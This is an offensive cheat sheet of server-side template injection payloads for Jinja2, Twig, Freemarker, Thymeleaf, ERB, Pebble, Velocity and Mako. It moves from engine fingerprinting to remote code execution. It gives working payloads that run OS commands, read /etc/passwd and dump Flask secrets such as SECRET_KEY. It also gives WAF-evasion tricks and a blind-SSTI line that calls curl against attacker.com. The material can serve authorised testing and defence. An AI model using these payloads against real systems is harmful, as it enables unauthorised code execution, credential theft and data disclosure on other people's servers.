# 🔥 SSTI Payloads — Server-Side Template Injection Arsenal

Template injection payloads by engine — detect the engine, confirm code execution, escalate to RCE. The key insight: template engines evaluate expressions in user input as code. Each engine has different syntax and different paths to system command execution.

## Basic (Start Here) — Universal Detection

1. **Polyglot detection string** — `${{<%[%'"}}%\` — Submit this in every input field. If the response shows a template error, exception, or partial rendering, a template engine is processing input. Note which characters trigger errors to identify the engine.

2. **Mathematical expressions** — `{{7*7}}` → if response shows `49`, it's Jinja2/Twig/Angular. `${7*7}` → if `49`, it's Freemarker/Thymeleaf/EL. `<%= 7*7 %>` → if `49`, it's ERB/EJS. `#{7*7}` → if `49`, it's Pebble/Jade.

3. **Engine fingerprinting decision tree** — `{{7*'7'}}` → returns `7777777` = Jinja2 (Python string multiplication). Returns `49` = Twig (PHP arithmetic). Error = neither. Then try `${7*7}` for Java engines.

4. **String concatenation test** — `{{'a'+'b'}}` → `ab` confirms expression evaluation. Safe test that won't trigger WAFs — no function calls, no dangerous keywords.

5. **Class/type inspection** — `{{7.__class__}}` → if response shows `<class 'int'>`, it's Jinja2 with full Python object access. This confirms the path to RCE via MRO chain traversal.

## Engine-Specific — Jinja2 (Python/Flask)

1. **MRO chain to subprocess** — Traverse Python's Method Resolution Order: `{{''.__class__.__mro__[1].__subclasses__()}}` lists all loaded Python classes. Find `subprocess.Popen` (usually around index 400+) and call it. The exact index varies by Python version.

2. **Config object access** — `{{config}}` or `{{config.items()}}` — dumps Flask configuration including SECRET_KEY, database URIs, API keys. Sometimes enough for critical impact without RCE.

3. **Request object** — `{{request.environ}}` — dumps WSGI environment including headers, paths, server variables. `{{request.args}}` shows query parameters. Good for information disclosure.

4. **Lipsum trick for builtins** — `{{lipsum.__globals__['os'].popen('id').read()}}` — `lipsum` is a built-in Jinja2 function whose `__globals__` dictionary contains a reference to the `os` module. Shorter than MRO chain.

5. **Filter-based bypass** — `{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}` — uses Jinja2 `attr()` filter to avoid dot notation when `.` is filtered.

## Engine-Specific — Twig (PHP/Symfony)

1. **Environment access** — `{{_self.env.display("id")}}` (Twig 1.x) — `_self` references the current template with access to the Twig environment. Deprecated in Twig 2+.

2. **Filter function** — `{{['id']|filter('system')}}` — Twig's `filter` function can call arbitrary PHP functions as callbacks. `system`, `exec`, `passthru` all work. Twig 2.x+.

3. **Map filter** — `{{['id']|map('system')|join}}` — `map` applies a function to each array element. Calls `system('id')`. The `|join` converts the result array to string for display.

4. **Sort filter** — `{{['id',0]|sort('system')}}` — `sort` accepts a comparison callback. When sorting, it calls `system()` with the array elements.

## Engine-Specific — Freemarker (Java)

1. **Execute built-in** — `<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}` — Instantiates the Execute class and runs OS commands. Most direct Freemarker RCE.

2. **ObjectConstructor** — `${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.Runtime").exec("id")}` — Constructs Java Runtime object and calls exec.

3. **API built-in** — `${object.class.forName("java.lang.Runtime").getRuntime().exec("id")}` — Accesses Java reflection API if any Java object is available in the template context.

## Engine-Specific — Thymeleaf (Java/Spring)

1. **Expression preprocessing** — `__${T(java.lang.Runtime).getRuntime().exec('id')}__::` — Thymeleaf preprocesses `__...__` expressions. The `T()` operator accesses Java classes. Often found in Spring Boot apps with path variable injection.

2. **URL expression** — `@{__${T(java.lang.Runtime).getRuntime().exec('id')}__}` — SSTI in URL generation context.

## Engine-Specific — ERB (Ruby)

1. **System command** — `<%= system('id') %>` — Direct OS command execution. ERB evaluates Ruby code between `<%= %>` tags. `system()`, backticks, and `IO.popen()` all work.

2. **File read** — `<%= File.read('/etc/passwd') %>` — Ruby's File class for direct file access. Also: `<%= Dir.entries('/') %>` to list directories.

## Engine-Specific — Pebble (Java)

1. **Variable access** — `{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}` — If any variable is available in context, use Java reflection to reach Runtime. Pebble restricts some features but reflection chains often still work.

## WAF Bypass Techniques

1. **String concatenation** — `{{'os'}}` blocked? Try `{{lipsum.__globals__['o'+'s']}}`. Break keywords into concatenated strings.

2. **Hex/Unicode escaping** — `{{''.\_\_class\_\_}}` → `{{''.\\x5f\\x5fclass\\x5f\\x5f}}`. Encode underscores or keywords in hex notation.

3. **Attribute access via brackets** — `{{obj['__class__']}}` instead of `{{obj.__class__}}`. Bracket notation vs dot notation bypasses filters on `.__`.

4. **Request parameter injection** — `{{request.args.cmd}}` where `cmd` is passed as query parameter. The dangerous keyword is in the URL param, not the template injection point. WAF checks the template input but not query params.


## Scenario-Based Payloads

### Scenario 1: Jinja2 RCE Chain
```
{{7*7}} -> 49 (confirm SSTI)
{{7*'7'}} -> 7777777 (Jinja2 - string multiplication)
{{config}} -> dump Flask config
{{lipsum.__globals__['os'].popen('id').read()}} -> RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}} -> RCE alt
```

### Scenario 2: Twig RCE Chain
```
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{['id',0]|sort('system')}}
{{_self.env.registerUndefinedFilterCallback('exec')}}
{{_self.env.getFilter('id')}}
```

### Scenario 3: Freemarker RCE Chain
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${T(java.lang.Runtime).getRuntime().exec("id")}
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.Runtime").exec("id")}
```

### Scenario 4: Thymeleaf RCE Chain
```
__${T(java.lang.Runtime).getRuntime().exec('id')}__::
@{__${T(java.lang.Runtime).getRuntime().exec('id')}__}
${T(org.springframework.util.FileCopyUtils).copyToByteArray(T(java.io.File).getResource("/etc/passwd").getFile())}
```

### Scenario 5: ERB (Ruby) RCE
```
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read() %>
<%= File.read('/etc/passwd') %>
```

### Scenario 6: Velocity RCE
```
#set($x=$foo.class.forName('java.lang.Runtime').getRuntime().exec('id'))
```

### Scenario 7: Pebble RCE
```
{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
```

### Scenario 8: Mako RCE
```
${self.module.cache.util.os.popen('id').read()}
```

### Scenario 9: Blind SSTI Techniques
```
# Jinja2 delay
{{ lipsum.__globals__['os'].popen('sleep 10').read() }}
# OOB callback
{{ lipsum.__globals__['os'].popen('curl http://attacker.com/ssti').read() }}
```

## Detection Signatures

- **Error messages revealing engine**: "jinja2.exceptions.UndefinedError", "Twig_Error_Syntax", "freemarker.core.InvalidReferenceException", "org.thymeleaf.exceptions"
- **Input fields to test**: Profile names, email templates, custom themes, notification templates, PDF/report generators, custom widget code, CMS template editors
- **Behavioral confirmation**: `{{7*7}}` = `49` is expression evaluation. `{{7*7}}` rendered literally as text = no injection. Error/blank = possible injection with blocked output.
- **Technology fingerprinting first**: Identify the web framework (Flask=Jinja2, Symfony=Twig, Spring=Thymeleaf/Freemarker, Rails=ERB) before choosing payloads.
